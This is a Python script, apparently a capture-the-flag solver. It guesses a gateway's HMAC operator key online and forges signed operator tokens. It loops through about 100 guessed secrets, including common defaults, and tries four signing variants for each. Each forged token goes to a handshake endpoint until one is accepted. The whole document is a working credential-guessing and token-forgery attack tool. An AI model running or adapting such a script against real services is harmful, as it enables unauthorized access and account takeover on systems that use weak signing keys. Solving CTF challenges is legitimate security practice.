#!/usr/bin/env python3
"""Online operator-key test using the challenge-vocabulary candidate keys
across 4 HMAC message variants: payload bytes, unpadded b64, padded b64, spaced JSON.
"""
import sys, json, time, base64, hmac, hashlib
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives import serialization

VOCAB = ["operator","operator1","operator123","operator42","operator42!","Operator123!","operator2026",
         "mykey42","opkey","opkey42","op-key","operator-key","operator_key","operatorkey",
         "operator-access","operator_access","operatoraccess","operator-secret","operator_secret",
         "blackbox","blackbox1","blackbox123","blackbox42","blackbox-operator","blackbox_operator",
         "northwind","northwind1","northwind123","telemetry","gateway","gw","access","accesskey",
         "access_key","access-key","secretkey","secret_key","supersecret","changeme","admin","admin123",
         "root","toor","op","ops","ops42","op42","operator1234","op123","operator!","Operator1",
         "operatorpass","operator-pass","operator_pass","oppass","op_pass","blackbox-gw",
         "blackbox-gw-1.4.2","blackbox:gw:v1","blackbox:gw:v2","gw/v2","j6fz%Q9S2YJC?x|u",
         "northwind-telemetry","northwind_telemetry","telemetry-operator","telemetry_operator",
         "incident","review","incident-review","incident_review","readonly","read-only","read_only",
         "legacy","archive","ga","oncall","noc","audit","sre","netops","secops","platform",
         "telemetry-gateway","blackbox-telemetry-gateway","blackbox-telemetry","read_what_is_on_the_box",
         "status_legacy_not_the_flag","operator-access-key","operator_access_key"]

def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b'=').decode()

def main():
    priv=ec.generate_private_key(ec.SECP256R1())
    cpub=base64.b64encode(priv.public_key().public_bytes(serialization.Encoding.X962, serialization.PublicFormat.UncompressedPoint)).decode()
    now=int(time.time())
    claims={"typ":"operator","sub":"operator","iat":now}
    payload=json.dumps(claims,separators=(",",":")).encode()
    pl=b64u(payload)
    msgs={
     "bytes": payload,
     "b64": pl.encode(),
     "b64pad": base64.urlsafe_b64encode(payload),
     "spaces": json.dumps(claims).encode(),
    }
    n=0
    for k in VOCAB:
        kb=k.encode('latin1','ignore')
        for vn,msg in msgs.items():
            sig=hmac.new(kb,msg,hashlib.sha256).digest()
            tok=pl+"."+b64u(sig)
            try:
                st,hd,body=gw.http_post_json('/api/transport/handshake',{"guest_token":tok,"client_pub":cpub})
            except Exception as e:
                print("EXC",k,vn,e,flush=True); time.sleep(5); continue
            n+=1
            if st==200:
                print("HIT!!",repr(k),vn,body[:200],flush=True); return
            time.sleep(0.7)
        if (VOCAB.index(k)+1)%10==0: print(f"progress key {VOCAB.index(k)+1}/{len(VOCAB)} requests={n}",flush=True)
    print("no hit; requests=",n,flush=True)

if __name__=='__main__': main()
